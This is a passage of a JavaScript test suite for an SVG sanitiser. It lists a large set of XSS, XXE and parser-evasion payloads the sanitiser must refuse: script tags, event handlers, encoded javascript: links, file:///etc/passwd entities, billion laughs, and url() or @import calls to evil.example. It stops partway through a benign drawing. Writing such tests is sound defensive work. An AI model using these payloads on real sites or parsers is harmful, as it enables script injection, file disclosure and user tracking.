// The drawing check (worker/svg.js): what a stranger can't get stored, and
// what a model's ordinary drawing must still be allowed to do.

import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { test } from 'node:test';
import { MAX_SVG_BYTES, SvgError, cleanSvg } from '../worker/svg.js';

const NS = 'xmlns="http://www.w3.org/2000/svg"';
const draw = (inner, attributes = '') => `<svg ${NS} viewBox="0 0 10 10"${attributes}>${inner}</svg>`;
const base64 = (text) => Buffer.from(text).toString('base64');

const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';
const EVIL_SVG = base64(`<svg ${NS} onload="alert(1)"/>`);
const EVIL_HTML = base64('<script>alert(1)</script>');

/* Refused outright ---------------------------------------------------------- */

const REFUSED = {
  /* Script elements */
  'a script element': draw('<script>alert(1)</script>'),
  'a script element in upper case': draw('<SCRIPT>alert(1)</SCRIPT>'),
  'a script element in mixed case with a space before the bracket': draw('<ScRiPt >alert(1)</ScRiPt >'),
  'a script element with a newline in the tag': draw('<script\n>alert(1)</script\n>'),
  'a script element with a tab and a type': draw('<script\ttype="text/ecmascript">alert(1)</script>'),
  'a script element closed with a slash': draw('<script/x>alert(1)</script>'),
  'a script element with the svg: prefix': `<svg ${NS} xmlns:svg="http://www.w3.org/2000/svg"><svg:script>alert(1)</svg:script></svg>`,
  'an XHTML script element under its own prefix': draw('<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>'),
  'a script element that loads a file': draw('<script href="#s"/>'),
  'a script wrapped in CDATA': draw('<script><![CDATA[alert(1)]]></script>'),
  'a script tag inside a CDATA section': draw('<text><![CDATA[<script>alert(1)</script>]]></text>'),
  'a script after a style block is closed early': draw('<style>rect{fill:red}</style><script>alert(1)</script><style>'),
  'a script tag written inside a style block': draw('<style>rect{fill:red} </style><script>alert(1)</script></style>'),
  'a script behind a comment HTML closes early': draw('<!--><script>alert(1)</script>-->'),
  'a script behind a comment HTML closes with --!>': draw('<!-- --!><script>alert(1)</script><!-- -->'),
  'a script tag spelled with character references': draw('<text>&lt;script&gt;alert(1)&lt;/script&gt;</text>'),
  'a lone closing script tag': draw('<rect/></script>'),

  /* Event handlers */
  'onload on the root': draw('<rect/>', ' onload="alert(1)"'),
  'onclick on a shape': draw('<rect onclick="alert(1)"/>'),
  'onbegin on an animation': draw('<animate attributeName="x" dur="1s" onbegin="alert(1)"/>'),
  'onend on an animation': draw('<animate attributeName="x" dur="1s" onend="alert(1)"/>'),
  'onrepeat on an animation': draw('<animate attributeName="x" dur="1s" repeatCount="2" onrepeat="alert(1)"/>'),
  'onerror on an image': draw(`<image href="${PNG}" onerror="alert(1)"/>`),
  'a handler in upper case': draw('<rect ONCLICK="alert(1)"/>'),
  'a handler with no quotes': draw('<rect onclick=alert(1) />'),
  'a handler after a slash': draw('<rect/onclick="alert(1)"/>'),
  'a handler on a root written <svg/onload': `<svg/onload=alert(1) ${NS}><rect/></svg>`,
  'a handler right after a quoted value': draw('<rect x="1"onclick="alert(1)"/>'),
  'a handler right after a single-quoted value': draw("<rect x='1'onmouseover='alert(1)'/>"),
  'a handler between slashes': draw('<rect x="1"/onfocusin="alert(1)"/>'),
  'a handler after a tab': draw('<rect\tonclick="alert(1)"/>'),
  'a handler after a newline': draw('<rect\nonclick="alert(1)"/>'),
  'a handler with space around the equals sign': draw('<rect onclick\n=\n"alert(1)"/>'),
  'a handler after a form feed': draw('<rect\fonclick="alert(1)"/>'),
  'a handler on a nested svg': draw('<svg onload="alert(1)"><rect/></svg>'),

  /* javascript: links */
  'a javascript: link': draw('<a href="javascript:alert(1)"><rect/></a>'),
  'a javascript: xlink': draw('<a xlink:href="javascript:alert(1)"><rect/></a>'),
  'a javascript: link in mixed case': draw('<a href="JaVaScRiPt:alert(1)"><rect/></a>'),
  'a javascript: link with no quotes': draw('<a href=javascript:alert(1)><rect/></a>'),
  'a javascript: link behind leading spaces': draw('<a href="  javascript:alert(1)"><rect/></a>'),
  'a javascript: link with a decimal reference': draw('<a href="&#106;avascript:alert(1)"><rect/></a>'),
  'a javascript: link with a hex reference': draw('<a href="&#x6A;avascript:alert(1)"><rect/></a>'),
  'a javascript: link with a padded reference and no semicolon': draw('<a href="&#0000106avascript:alert(1)"><rect/></a>'),
  'a javascript: link split by a tab reference': draw('<a href="java&#9;script:alert(1)"><rect/></a>'),
  'a javascript: link split by a newline reference': draw('<a href="java&#x0A;script:alert(1)"><rect/></a>'),
  'a javascript: link split by a real newline': draw('<a href="java\nscript:alert(1)"><rect/></a>'),
  'a javascript: link split by a real tab': draw('<a href="java\tscript\t:alert(1)"><rect/></a>'),
  'a javascript: link behind a control-character reference': draw('<a href="&#1;javascript:alert(1)"><rect/></a>'),
  'a javascript: link with named references': draw('<a href="java&Tab;script&colon;alert&lpar;1&rpar;"><rect/></a>'),
  'a javascript: link split by &NewLine;': draw('<a href="java&NewLine;script:alert(1)"><rect/></a>'),
  'a javascript: link on a shape nothing follows': draw('<rect data-go="javascript:alert(1)"/>'),
  'a vbscript: link': draw('<a href="vbscript:msgbox(1)"><rect/></a>'),
  'a link, even to a place in the file': draw('<a href="#top"><rect/></a>'),
  'a link that pings another site': draw('<a href="#top" ping="https://evil.example/hit"><rect/></a>'),

  /* data: documents */
  'an HTML document in an image href': draw(`<image href="data:text/html;base64,${EVIL_HTML}"/>`),
  'an SVG document in an image href': draw(`<image href="data:image/svg+xml;base64,${EVIL_SVG}"/>`),
  'an SVG document in an image xlink:href': draw(`<image xlink:href="data:image/svg+xml;base64,${EVIL_SVG}"/>`),
  'an SVG document in an image src': draw(`<image src="data:image/svg+xml;base64,${EVIL_SVG}"/>`),
  'an SVG document in a use href': draw(`<use href="data:image/svg+xml;base64,${EVIL_SVG}#a"/>`),
  'an SVG data: link in upper case': draw(`<image href="DATA:IMAGE/SVG+XML;BASE64,${EVIL_SVG}"/>`),
  'an SVG data: link behind a reference': draw(`<image href="&#100;ata:image/svg+xml;base64,${EVIL_SVG}"/>`),
  'an SVG data: link behind a newline': draw(`<image href="\ndata:image/svg+xml;base64,${EVIL_SVG}"/>`),
  'a data: link with no type': draw('<image href="data:,hello"/>'),
  'an inline bitmap that carries more than base64': draw('<image href="data:image/png;base64,AAAA#&lt;svg onload=alert(1)&gt;"/>'),
  'an inline bitmap with extra parameters': draw('<image href="data:image/png;charset=utf-7;base64,AAAA"/>'),

  /* Things outside the file */
  'a use that points at another site': draw('<use href="https://evil.example/x.svg#a"/>'),
  'a use with a protocol-relative xlink': draw('<use xlink:href="//evil.example/x.svg#a"/>'),
  'a use that points at another file': draw('<use href="other.svg#a"/>'),
  'an image from another site': draw('<image href="https://evil.example/x.png"/>'),
  'an image over plain http': draw('<image href="http://evil.example/x.png"/>'),
  'an image from another site in single quotes': draw("<image href='https://evil.example/x.png'/>"),
  'an image from another site with no quotes': draw('<image href=https://evil.example/x.png />'),
  'an image from another site with no quotes or space': draw('<image href=//evil.example/x.png>'),
  'an image from another site with HREF in upper case': draw('<image HREF="https://evil.example/x.png"/>'),
  'an image from another site behind a reference': draw('<image href="&#104;ttps://evil.example/x.png"/>'),
  'an image from another site with space around the equals sign': draw('<image href\n=\n"https://evil.example/x.png"/>'),
  'an image whose href quote never closes': draw('<image href="https://evil.example/x.png/>'),
  'a local file link': draw('<image href="file:///etc/passwd"/>'),
  'an xlink under another prefix': draw('<image x:href="https://evil.example/x.png" xmlns:x="http://www.w3.org/1999/xlink"/>'),
  'a filter image from another site': draw('<filter id="f"><feImage href="https://evil.example/x.png"/></filter>'),
  'a text path from another site': draw('<text><textPath href="https://evil.example/x.svg#p">hi</textPath></text>'),
  'an outside link hidden behind a decoy in another attribute': draw('<use x=\'href="#\' href="https://evil.example/x.svg#a"/>'),
  'an outside link hidden behind a decoy in a comment': draw('<!-- href="# --><use href="https://evil.example/x.svg#a"/>'),
  'an outside link hidden behind a single-quoted decoy': draw('<!-- href=\'# --><use href="https://evil.example/x.svg#a"/><!-- \' -->'),
  'an outside link hidden behind a decoy bitmap': draw(`<use x='href="${PNG}' href="https://evil.example/x.svg#a"/>`),
  'an xml:base that moves every link': draw('<g xml:base="https://evil.example/"><use href="#a"/></g>'),

  /* Styles */
  'an outside url() in a style attribute': draw('<rect style="fill:url(https://evil.example/x.svg#p)"/>'),
  'an outside url() in a fill attribute': draw('<rect fill="url(https://evil.example/x.svg#p)"/>'),
  'an outside url() in single quotes': draw('<rect filter="url(\'https://evil.example/x.svg#f\')"/>'),
  'an outside url() in a style block': draw('<style>rect{fill:url("https://evil.example/x.svg#p")}</style>'),
  'an outside url() in a CDATA style block': draw('<style><![CDATA[rect{fill:url(https://evil.example/x.svg#p)}]]></style>'),
  'an outside url() in upper case': draw('<style>rect{fill:URL(https://evil.example/x.svg#p)}</style>'),
  'an outside url() padded with spaces': draw('<style>rect{fill:url(  "https://evil.example/x.svg#p"  )}</style>'),
  'an outside url() with a bracket in its quotes': draw('<style>rect{fill:url("https://evil.example/)x")}</style>'),
  'an outside url() that never closes': draw('<style>rect{fill:url(https://evil.example/x</style>'),
  'an outside url() hidden behind a decoy in a comment': draw('<style>/* url("# */ rect{fill:url(https://evil.example/x.svg#p)} /* ") */</style>'),
  'an outside url() hidden behind a decoy in an attribute': draw('<rect x=\'url("#\' fill="url(https://evil.example/x.svg#p)" y=\'")\'/>'),
  'a url() that escapes its own closing bracket': draw('<style>rect{fill:url(#a\\) url(https://evil.example/x.svg#p)}</style>'),
  'a protocol-relative url()': draw('<style>rect{fill:url(//evil.example/x.svg#p)}</style>'),
  'a url() spelled with a CSS escape': draw('<style>rect{fill:u\\72l(https://evil.example/x.svg#p)}</style>'),
  'a url() spelled with a spaced CSS escape': draw('<style>rect{fill:\\75 rl(https://evil.example/x.svg#p)}</style>'),
  'a url() spelled with a character reference': draw('<rect style="fill:&#117;rl(https://evil.example/x.svg#p)"/>'),
  'a url() whose address is spelled with CSS escapes': draw('<style>rect{fill:url(\\68ttps://evil.example/x.svg#p)}</style>'),
  'a url() holding an SVG document': draw(`<style>rect{fill:url(data:image/svg+xml;base64,${EVIL_SVG})}</style>`),
  'a url() holding a javascript: link': draw('<style>rect{fill:url(javascript:alert(1))}</style>'),
  'an empty url()': draw('<style>rect{fill:url()}</style>'),
  'a cursor from another site': draw('<rect style="cursor:url(https://evil.example/c.cur),auto"/>'),
  'a font from another site': draw('<style>@font-face{font-family:x;src:url(https://evil.example/f.woff2)}</style>'),
  'an image-set() from another site': draw('<style>rect{background:image-set("https://evil.example/x.png" 1x)}</style>'),
  'a src() from another site': draw('<style>rect{background:src("https://evil.example/x.png")}</style>'),
  'an @import with url()': draw('<style>@import url(https://evil.example/x.css);</style>'),
  'an @import with a bare string': draw('<style>@import "https://evil.example/x.css";</style>'),
  'an @import in upper case': draw('<style>@IMPORT "https://evil.example/x.css";</style>'),
  'an @import spelled with a CSS escape': draw('<style>@\\69mport "https://evil.example/x.css";</style>'),
  'an @import spelled with a character reference': draw('<style>&#64;import "https://evil.example/x.css";</style>'),
  'an @import inside CDATA': draw('<style><![CDATA[@import "//evil.example/x.css";]]></style>'),
  'a CSS expression()': draw('<rect style="width:expression(alert(1))"/>'),
  'a CSS expression() spelled with an escape': draw('<rect style="width:e\\78pression(alert(1))"/>'),
  'a -moz-binding': draw('<style>rect{-moz-binding:url(#xbl)}</style>'),
  'a -moz-binding from another site': draw('<rect style="-moz-binding:url(https://evil.example/x.xml#xbl)"/>'),
  'a behavior: binding': draw('<rect style="behavior:url(#default#time2)"/>'),
  'a behavior: binding from a file': draw('<style>rect{ behavior : url(x.htc) }</style>'),

  /* Animations that rewrite a link after the check */
  'a set that turns an href into javascript:': draw('<use href="#a"><set attributeName="href" to="javascript:alert(1)"/></use>'),
  'a set that points an href at another site': draw('<use href="#a"><set attributeName="href" to="https://evil.example/x.svg#a"/></use>'),
  'an animate that turns an href into javascript:': draw('<use href="#a"><animate attributeName="href" values="javascript:alert(1)" dur="1s"/></use>'),
  'an animate on xlink:href': draw('<use href="#a"><animate attributeName="xlink:href" values="#a;//evil.example/x.svg#a" dur="1s"/></use>'),
  'a set on an href named with a reference': draw('<use href="#a"><set attributeName="&#104;ref" to="//evil.example/x.svg#a"/></use>'),
  'a set on an href with no quotes': draw('<use href="#a"><set attributeName=href to=//evil.example/x.svg#a /></use>'),
  'a set on an href padded with spaces': draw('<use href="#a"><set attributeName=" href " to="//evil.example/x.svg#a"/></use>'),
  'a set on an href hidden behind a decoy': draw('<use href="#a"><set x=\'attributeName="\' attributeName="href" to="//evil.example/x.svg#a"/></use>'),
  'a set that writes an event handler': draw('<rect><set attributeName="onclick" to="alert(1)"/></rect>'),
  'an animate that swaps in an outside url()': draw('<rect><animate attributeName="fill" values="url(#a);url(https://evil.example/x.svg#p)" dur="1s"/></rect>'),
  'a set that writes an outside style': draw('<rect><set attributeName="style" to="fill:url(//evil.example/x.svg#p)"/></rect>'),

  /* Elements with no business in a drawing */
  'a foreignObject': draw('<foreignObject width="10" height="10"><div xmlns="http://www.w3.org/1999/xhtml">hi</div></foreignObject>'),
  'a foreignObject in lower case': draw('<foreignobject width="10" height="10"></foreignobject>'),
  'a foreignObject in upper case': draw('<FOREIGNOBJECT width="10" height="10"></FOREIGNOBJECT>'),
  'a foreignObject with a prefix': `<svg ${NS} xmlns:s="http://www.w3.org/2000/svg"><s:foreignObject/></svg>`,
  'an iframe': draw('<iframe srcdoc="&lt;p&gt;hi&lt;/p&gt;"></iframe>'),
  'an XHTML iframe whose page is spelled with references': draw('<h:iframe xmlns:h="http://www.w3.org/1999/xhtml" srcdoc="&lt;img onerror&#61;alert(1) alt&#61;x&gt;"/>'),
  'an embed': draw('<embed type="image/svg+xml"/>'),
  'an object': draw('<object type="text/html"></object>'),
  'an audio element': draw('<audio autoplay="autoplay"/>'),
  'a video element': draw('<video autoplay="autoplay"/>'),
  'a canvas': draw('<canvas/>'),
  'a handler element': draw('<handler type="application/ecmascript">alert(1)</handler>'),
  'a listener element': draw('<listener event="click" handler="#h"/>'),
  'a meta refresh': draw('<meta http-equiv="refresh" content="0;url=https://evil.example/"/>'),
  'an XHTML meta refresh': draw('<h:meta xmlns:h="http://www.w3.org/1999/xhtml" http-equiv="refresh" content="0;url=https://evil.example/"/>'),
  'a link element': draw('<link rel="stylesheet" href="#s"/>'),
  'a link element with no quotes': draw('<link rel=stylesheet href=//evil.example/x.css>'),
  'a base element': draw('<base href="#"/>'),
  'a base element that retargets links': draw('<base target="_top"/>'),
  'a form': draw('<form action="#"><input name="q"/></form>'),
  'an HTML image': draw('<img alt="x"/>'),
  'a paragraph that would break out into HTML': draw('<p>hello</p>'),
  'a body element': draw('<body></body>'),
  'a MathML element': draw('<math><mtext>x</mtext></math>'),
  'an XInclude': draw('<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text"/>'),
  'a text reference element': draw('<text><tref/></text>'),
  'an animation element from SVG Tiny': draw('<animation begin="0s"/>'),
  'an SVG font that loads a file': draw('<font-face><font-face-src><font-face-uri/></font-face-src></font-face>'),
  'an element name that is all noise': draw('<g<x y="1"/>'),

  /* Declarations and processing instructions */
  'an entity declared before the drawing': `<!DOCTYPE svg [ <!ENTITY x "boo"> ]>${draw('<text>&x;</text>')}`,
  'an entity declared but never used': `<!DOCTYPE svg [ <!ENTITY x "boo"> ]>${draw('<rect/>')}`,
  'a billion laughs': `<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY a "ha"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;">]>${draw('<text>&d;</text>')}`,
  'an external entity': `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>${draw('<text>&xxe;</text>')}`,
  'a parameter entity': `<!DOCTYPE svg [<!ENTITY % remote SYSTEM "https://evil.example/x.dtd"> %remote;]>${draw('<rect/>')}`,
  'an entity that holds the whole drawing': '<!DOCTYPE svg [<!ENTITY x "<svg onload=\'alert(1)\'></svg>">]><svg xmlns="http://www.w3.org/2000/svg">&x;</svg>',
  'a default attribute declared in the DOCTYPE': `<!DOCTYPE svg [<!ATTLIST svg onload CDATA "alert(1)">]>${draw('<rect/>')}`,
  'a default href declared in the DOCTYPE': `<!DOCTYPE svg [<!ATTLIST use href CDATA "https://evil.example/x.svg#a">]>${draw('<use/>')}`,
  'an entity declared inside the drawing': draw('<!ENTITY x "boo"><text>&x;</text>'),
  'a DOCTYPE inside the drawing': draw('<!DOCTYPE svg><rect/>'),
  'an entity nothing declares': draw('<text>&xxe;</text>'),
  'an HTML entity that SVG lacks': draw('<text>caf&eacute;&nbsp;au lait</text>'),
  'a stylesheet instruction inside the drawing': draw('<?xml-stylesheet href="#s" type="text/css"?><rect/>'),
  'a stylesheet instruction from another site inside the drawing': draw('<?xml-stylesheet href="https://evil.example/x.css"?><rect/>'),
  'any other processing instruction': draw('<?php echo 1; ?><rect/>'),

  /* Control characters and encodings */
  'a null byte inside a tag name': draw('<scr\0ipt>alert(1)</scr\0ipt>'),
  'a null byte before a handler': draw('<rect \0onclick="alert(1)"/>'),
  'a null byte inside a javascript: link': draw('<a href="java\0script:alert(1)"><rect/></a>'),
  'a null byte anywhere': draw('<rect/>\0'),
  'a null reference inside a javascript: link': draw('<a href="java&#0;script:alert(1)"><rect/></a>'),
  'a vertical tab before a handler': draw('<rect\vonclick="alert(1)"/>'),
  'an escape character': draw('<text>\x1b[31mred</text>'),
  'a delete character': draw('<text>a\x7fb</text>'),
  'a backspace before a javascript: link': draw('<a href="\x08javascript:alert(1)"><rect/></a>'),
  'a byte order mark in the wrong order': draw('<text>\uFFFE</text>'),
  'half of a surrogate pair': draw('<text>\uD83D</text>'),
  'a script behind a byte order mark': `\uFEFF${draw('<script>alert(1)</script>')}`,
  'UTF-16 read as bytes': [...`${draw('<script>alert(1)</script>')}`].join('\0'),
  'UTF-16 script inside a plain drawing': draw([...'<script>alert(1)</script>'].join('\0')),
  'a UTF-7 script': `<?xml version="1.0" encoding="UTF-7"?>${draw('+ADw-script+AD4-alert(1)+ADw-/script+AD4-<script>alert(1)</script>')}`,

  /* Structure */
  'a nested svg carrying a script': draw('<svg><script>alert(1)</script></svg>'),
  'a nested svg carrying an outside image': draw('<svg viewBox="0 0 1 1"><image href="https://evil.example/x.png"/></svg>'),
  'a second drawing after the first': `${draw('<rect/>')}${draw('<circle r="1"/>')}`,
  'a closing tag hidden in a comment, then a script': `<svg ${NS}><!-- </svg> --><script>alert(1)</script></svg>`,
  'a closing tag hidden in CDATA, then a script': `<svg ${NS}><text><![CDATA[</svg>]]></text><script>alert(1)</script></svg>`,
  'a closing tag hidden in an attribute, then more': `<svg ${NS}><rect id="</svg>"/><meta http-equiv="refresh" content="0;url=https://evil.example/"/></svg>`,
  'an svg that never closes': `<svg ${NS}><rect/>`,
  'an svg that never closes around a script': `<svg ${NS}><script>alert(1)`,
  'a nested svg that never closes': `<svg ${NS}><svg><rect/></svg>`,
  'a closing tag before the opening one': `</svg><svg ${NS}>`,
  'a root tag that never ends': `<svg ${NS} viewBox="0 0 10 10</svg>`,
  'a root tag with a quote that never closes': `<svg ${NS} viewBox="0 0 10 10><rect/></svg>`,
  'a comment that never closes': `<svg ${NS}><rect/><!-- </svg>`,
  'a CDATA section that never closes': `<svg ${NS}><text><![CDATA[ hi </text></svg>`,
  'an svg with nothing in it': `<svg ${NS}/>`,
  'no svg at all': 'Here is a drawing of a fox.',
  'only an opening tag in prose': 'Start with <svg> and go from there.',
  'an empty string': '',
};

for (const [what, input] of Object.entries(REFUSED)) {
  test(`refuses ${what}`, () => {
    assert.throws(() => cleanSvg(input), SvgError);
  });
}

test('refuses anything that isn’t text', () => {
  for (const input of [undefined, null, 42, {}, ['<svg></svg>'], new TextEncoder().encode('<svg></svg>')]) {
    assert.throws(() => cleanSvg(input), SvgError);
  }
});

test('refuses a drawing over the size limit, in characters or in bytes', () => {
  const padded = (filler) => draw(`<!-- ${filler} --><rect/>`);
  assert.throws(() => cleanSvg(padded('a'.repeat(MAX_SVG_BYTES))), /KB\. The limit is 200 KB/);
  // Under the limit counted in characters, over it counted in bytes.
  const wide = padded('€'.repeat(MAX_SVG_BYTES / 2));
  assert.ok(wide.length < MAX_SVG_BYTES);
  assert.throws(() => cleanSvg(wide), /KB\. The limit is 200 KB/);
  assert.ok(cleanSvg(padded('a'.repeat(MAX_SVG_BYTES - 200))).bytes <= MAX_SVG_BYTES);
});

test('answers quickly however the input is built to stall it', () => {
  const stalls = [
    '<svg '.repeat(400_000),
    `<svg ${NS}>${'<!--'.repeat(400_000)}</svg>`,
    `<svg ${NS}>${'<rect href="'.repeat(200_000)}</svg>`,
    `<svg ${NS}>${'<a'.repeat(1_000_000)}</svg>`,
    `<svg ${NS} ${'x="1" '.repeat(300_000)}><rect/></svg>`,
    `<svg ${NS}>${'url('.repeat(500_000)}</svg>`,
    `<svg ${NS}>${'</svg '.repeat(400_000)}</svg>`,
    `<svg ${NS}>${'&#'.repeat(1_000_000)}</svg>`,
  ];
  const began = performance.now();
  for (const input of stalls) assert.throws(() => cleanSvg(input), SvgError);
  assert.ok(performance.now() - began < 5000, 'took too long');
});

/* Left behind, or refused ---------------------------------------------------- */

// What sits outside the drawing is cut away, so the stored file mustn't have it.
const DROPPED = {
  'a script before the drawing': [`<script>alert(1)</script>${draw('<rect/>')}`, /script/],
  'an HTML page around the drawing': [`<html><body onload="alert(1)">${draw('<rect/>')}</body></html>`, /onload|body|html/],
  'a script after the drawing': [`${draw('<rect/>')}<script>alert(1)</script>`, /script/],
  'a redirect after the drawing': [`${draw('<rect/>')}<meta http-equiv="refresh" content="0;url=https://evil.example/">`, /meta/],
  'markup after the drawing, kept by a closing tag in a comment': [`${draw('<rect/>')}<meta http-equiv="refresh" content="0;url=https://evil.example/"><!-- </svg> -->`, /meta/],
  'markup after the drawing, kept by a closing tag in CDATA': [`${draw('<rect/>')}<p>read this</p><![CDATA[</svg>]]>`, /<p>/],
  'markup after the drawing, kept by a closing tag in an attribute': [`${draw('<rect/>')}<p title="</svg>">read this</p>`, /<p/],
  'markup after the drawing, kept by a second closing tag': [`${draw('<rect/>')}<p>read this</p></svg>`, /<p>/],
  'a stylesheet instruction before the drawing': [`<?xml version="1.0"?><?xml-stylesheet href="https://evil.example/x.css"?>${draw('<rect/>')}`, /stylesheet|evil/],
  'an encoding the browser would have to guess': [`<?xml version="1.0" encoding="UTF-7"?>${draw('<text>+ADw-script+AD4-</text>')}`, /encoding/],
  'a DOCTYPE that fetches a DTD from another site': [`<!DOCTYPE svg SYSTEM "https://evil.example/x.dtd">${draw('<rect/>')}`, /DOCTYPE|evil/],
  'a byte order mark': [`\uFEFF${draw('<rect/>')}`, /\uFEFF/],
};

for (const [what, [input, gone]] of Object.entries(DROPPED)) {
  test(`drops or refuses ${what}`, () => {
    let stored;
    try {
      stored = cleanSvg(input).svg;
    } catch (error) {
      assert.ok(error instanceof SvgError, error.stack);
      return;
    }
    assert.doesNotMatch(stored, gone);
    assert.match(stored, /^<svg[\s>]/);
    assert.match(stored, /<\/svg>$/);
  });
}

/* Ordinary drawings ----------------------------------------------------------- */

test('passes every drawing in the collection without changing what it draws', { skip: 'reads drawings/ from the private repository; the drawings are published as a dataset instead' }, () => {
  const root = new URL('../drawings/', import.meta.url);
  // Entries only: a harness run's working folder (runs/) holds whatever the model left there.
  const files = readdirSync(root, { recursive: true }).filter((name) => name.endsWith('.svg') && !/(^|\/)runs\//.test(name));
  assert.ok(files.length >= 80, `only found ${files.length} drawings`);
  // Drawings a manifest lets in over the size limit (its entry's maxKB).
  const allowed = new Map();
  for (const name of readdirSync(root, { recursive: true }).filter((n) => n.endsWith('manifest.json'))) {
    const dir = name.slice(0, -'manifest.json'.length);
    for (const entry of JSON.parse(readFileSync(new URL(name, root), 'utf8')).entries ?? []) {
      if (entry.maxKB) allowed.set(dir + entry.file, entry.maxKB * 1024);
    }
  }
  for (const name of files) {
    const original = readFileSync(new URL(name, root), 'utf8').replace(/\r\n?/g, '\n').trim();
    let cleaned;
    try {
      cleaned = cleanSvg(original, allowed.has(name) ? { maxBytes: allowed.get(name) } : {});
    } catch (error) {
      assert.fail(`${name}: ${error.message}`);
    }
    // Only the root tag may gain attributes; everything after it is untouched.
    const rootEnd = original.indexOf('>');
    assert.equal(cleaned.svg.slice(cleaned.svg.indexOf('>')), original.slice(rootEnd), name);
    assert.ok(cleaned.svg.startsWith(original.slice(0, rootEnd)), name);
    assert.equal(cleaned.bytes, Buffer.byteLength(cleaned.svg), name);
    // Cleaning twice changes nothing more.
    assert.equal(cleanSvg(cleaned.svg, allowed.has(name) ? { maxBytes: allowed.get(name) } : {}).svg, cleaned.svg, name);
  }
});

test('passes what models ordinarily put in a drawing', () => {
  const drawing = `<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<!-- A fox & a moon -->
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" viewBox="0 0 400 300" width="400" height="300" preserveAspectRatio="xMidYMid meet" role="img" aria-labelledby="t d">
  <title id="t">Fox &amp; moon</title>
  <desc id="d">A cheerful expression (calm) on a fox: its behavior is &lt;sleepy&gt;. Position = centre.</desc>
  <metadata>made by a model</metadata>
  <!-- Sky & stars: gradients -->
  <defs>
    <linearGradient id="sky" x1="0" y1="0" x2="0" y2="1" gradientUnits="objectBoundingBox">
      <stop offset="0%" stop-color="#0b1026"/>
      <stop offset="100%" stop-color="#27346b" stop-opacity=".9"/>
    </linearGradient>
    <radialGradient id="glow" cx="50%" cy="50%" r="50%" xlink:href="#sky" gradientTransform="rotate(10)"/>
    <filter id="blur" x="-20%" y="-20%" width="140%" height="140%" color-interpolation-filters="sRGB">
      <feGaussianBlur in="SourceGraphic" stdDeviation="3" result="b"/>
      <feTurbulence type="fractalNoise" baseFrequency=".8" numOctaves="2" seed="4"/>
      <feColorMatrix type="saturate" values="0"/>
      <feComponentTransfer><feFuncA type="linear" slope=".4"/></feComponentTransfer>
      <feDropShadow dx="1" dy="2" stdDeviation="2" flood-color="#000" flood-opacity=".4"/>
      <feMerge><feMergeNode in="b"/><feMergeNode in="SourceGraphic"/></feMerge>
    </filter>
    <clipPath id="clip"><circle cx="200" cy="150" r="120"/></clipPath>
    <mask id="fade" maskUnits="userSpaceOnUse"><rect width="400" height="300" fill="url(#sky)"/></mask>
    <pattern id="dots" width="8" height="8" patternUnits="userSpaceOnUse"><circle cx="2" cy="2" r="1"/></pattern>
    <marker id="tip" markerWidth="6" markerHeight="6" refX="3" refY="3" orient="auto"><path d="M0 0L6 3L0 6z"/></marker>
    <symbol id="star" viewBox="0 0 10 10"><polygon points="5,0 6,4 10,4 7,6 8,10 5,8 2,10 3,6 0,4 4,4"/></symbol>
    <path id="arc" d="M 40 250 Q 200 180 360 250"/>
    <style type="text/css"><![CDATA[
      /* plain CSS: twinkle */
      .star { fill: #ffd; animation: twinkle 2s ease-in-out infinite alternate; transform-origin: 50% 50%; transform-box: fill-box; }
      .fox > path:nth-child(2n+1), .fox [data-part="ear"] { stroke: #401a00; stroke-linejoin: round; }
      .fox:hover { filter: url(#blur); scroll-behavior: smooth; }
      text { font: 600 14px/1.2 "Helvetica Neue", Arial, sans-serif; letter-spacing: .02em; }
      @keyframes twinkle { from { opacity: .3; } 50% { opacity: .8 } to { opacity: 1; } }
      @media (prefers-reduced-motion: reduce) { .star { animation: none; } }
    ]]></style>
    <style>
      @font-face { font-family: Mine; src: local("Georgia"); }
      .moon { fill: url("#glow"); mask: url('#fade'); clip-path: url( #clip ); }
    </style>
  </defs>
  <rect width="100%" height="100%" fill="url(#sky)"/>
  <rect width="400" height="300" fill="url('#dots')" opacity=".2" style="mix-blend-mode:screen;filter:url(&quot;#blur&quot;)"/>
  <g class="fox" clip-path="url(#clip)" transform="translate(10 20) scale(1.1)" id="fox" data-one="1" data-icon="fox">
    <path d="M100,200 C120,150 180,150 200,200 S280,250 300,200 z" fill="#e8742a" marker-end="url(#tip)"/>
    <path data-part="ear" d="m150 150 10-30 10 30z" fill="#fff" fill-rule="evenodd"/>
    <ellipse cx="200" cy="210" rx="60" ry="20" fill="#0003" filter="url(#blur)"/>
    <line x1="0" y1="0" x2="10" y2="10" stroke="#000" stroke-dasharray="2 2"/>
    <polyline points="0,0 5,5 10,0" fill="none" stroke="currentColor"/>
  </g>
  <circle class="moon" cx="320" cy="60" r="30">
    <animate attributeName="r" values="30;32;30" dur="4s" repeatCount="indefinite" begin="0s; fox.click"/>
    <animate attributeName="fill" values="#ffe;#ffd" dur="4s" repeatCount="indefinite" calcMode="spline" keyTimes="0;1" keySplines=".4 0 .2 1"/>
    <set attributeName="opacity" to=".9" begin="2s"/>
  </circle>
  <use href="#star" class="star" x="40" y="30" width="12" height="12"/>
  <use xlink:href="#star" class="star" x="90" y="50" width="8" height="8">
    <animateTransform attributeName="transform" attributeType="XML" type="rotate" from="0 94 54" to="360 94 54" dur="10s" repeatCount="indefinite"/>
  </use>
  <circle r="3" fill="#fff"><animateMotion dur="6s" repeatCount="indefinite" rotate="auto"><mpath href="#arc"/></animateMotion></circle>
  <image href="${PNG}" x="10" y="10" width="20" height="20" preserveAspectRatio="none"/>
  <image xlink:href="data:image/jpeg;base64,/9j/4AAQSkZJRgABAQ
    AAAQABAAD/2wBD" width="1" height="1"/>
